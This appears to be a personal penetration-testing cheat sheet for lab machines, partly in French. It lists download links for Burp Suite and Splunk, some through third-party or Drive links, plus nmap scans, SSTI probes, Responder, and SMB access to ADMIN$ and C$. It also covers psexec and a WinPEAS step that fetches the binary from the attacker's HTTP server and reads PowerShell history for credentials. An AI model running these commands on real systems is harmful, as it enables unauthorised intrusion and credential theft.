# BURP Suite for Windows

![](https://migsoft.ru/upload/iblock/066/lgw8eynipj7yky90we9arouef6esb0ts.png)  

STEP 1
**Go download Java JDK** (JDK Development Kit)
       
**-->** [jdk-23_windows-x64_bin.exe](https://download.oracle.com/java/23/latest/jdk-23_windows-x64_bin.exe)    
_x64 Windows Installer executable_ (md5:4f7ebd6583f0478d29181d33df556698)      

_Download latest version on [oracle.com](https://www.oracle.com/java/technologies/downloads/#jdk23-windows)_   
**install (or update) Java JDK !**    

***

STEP 2
**Download Burp Suite** 

**--> latest version** [Burp Suite Community Edition](https://portswigger.net/burp/releases/download)   

**-->** [Burp Suite Professional v2021.10.3](https://portswigger.net/burp/releases/download?product=pro&type=Jar&version=2021.10.3)      
(md5:f5ac12053860cd87e6b8c0dd42ec6a3c)    

**-->** [Burp on Drive](https://drive.google.com/drive/folders/1u0Glp0FwLFyv3pnWUr9XuVCGAmmtt0j-?usp=drive_link)   



***
# Splunk Enterprise

Liens de téléchargement version 9.3.1    
--> [Direct link generate](https://splunkpkg.frankwayne.com/download?product=splunkenterprise&architecture=x86_64&platform=windows&version=9.3.1&filename=msi)   
--> [Update link](https://splunkpkg.frankwayne.com/download?product=splunk&architecture=x86_64&platform=windows&version=9.3.1&filename=msi&return=text)   
--> [Download Link from Splunk.com](https://download.splunk.com/products/splunk/releases/9.3.1/windows/splunk-9.3.1-0b8d769cb912-x64-release.msi)    





***

# NMAP

`nmap -p- -sV -sC -v --min-rate=5000`  

`nmap -sP -vv -T5 --packet-trace 10.129.229.4`  

si blocage des pings : `nmap -sC -Pn`   

SCAN AGRESSIF : `nmap -sCVT -Pn -T5 -p- -vv -A 10.129.128.93`  
scan UDP : ```sudo nmap -sU```


`-sC`  Performs a script scan using the default set of scripts. It is equivalent to -- script=default. Some of the scripts in this category are considered intrusive and should not be run against a target network without permission. 

`-sV` Enables version detection, which will detect what versions are running on what port.

`-p-`  This flag scans for all TCP ports ranging from 0-65535

`--min-rate` : This is used to specify the minimum number of packets Nmap should send per second; it speeds up the scan as the number goes higher



***

# Node.JS

Server-side template injection
In order to exploit a potential SSTI vulnerability we will need to first confirm its existence.
```
	{{7*7}} 
	${7*7} 
	<%= 7*7 %> 
	${{7*7}} 
	#{7*7}
```


***

# Responder

Responder can do many different kinds of attacks
git clone https://github.com/lgandx/Responder

`sudo python3 Responder.py -I tun0`

***

# SMB
Server Message Block     - port 445

PORT    STATE SERVICE  
135/tcp open  msrpc  
139/tcp open  netbios-ssn  
445/tcp open  microsoft-ds

Host script results:  
| smb2-security-mode:   
|   311:   
|_    Message signing enabled but not required  
| smb2-time:   
|   date: 2023-04-28T09:24:59  
|_  start_date: N/A  
 
## SMBClient

`apt install smbclient`  

`smbclient -L TARGET -U Administrator`
  
-L : List available shares on the target.   
-U : Login identity to use.  

trying :  

SMB Unprotected C$ share  
`smbclient \\\\10.10.10.131\\ADMIN$ -U Administrator`  
`smbclient \\\\10.10.10.131\\C$ -U Administrator`  


-----------

Option B: **Impacket**
psexec.py is part of the Impacket framework

INSTALLATION :   
`git clone https://github.com/SecureAuthCorp/impacket.git`   
`cd impacket`   
`pip3 install .`   

OR:   

`sudo python3 setup.py install`   

In case you are missing some modules:   
`pip3 install -r requirements.txt`   

# SSH

## Tunneling

`ssh -L 1234:localhost:5432 monuser@{target_IP}`   

#Wappalyzer

Wappalyzer est une extension Firefox qui identifie les logiciels utilisés par les sites web.   
wappalyzer extension pour firefox/chrome / ...



# WinPEAS  
Privilege escalation on Windows   

Download : https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/winPEASx64.exe  


`python3 -m http.server 80`   
`powershell wget http://10.10.14.9/winPEASx64.exe -outfile winPEASx64.exe`  

`PS .\winPEASx64.exe`  

Powershell command : `type ConsoleHost_history.txt`  
file is here : C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\  

`psexec.py administrator@{TARGET_IP}`  
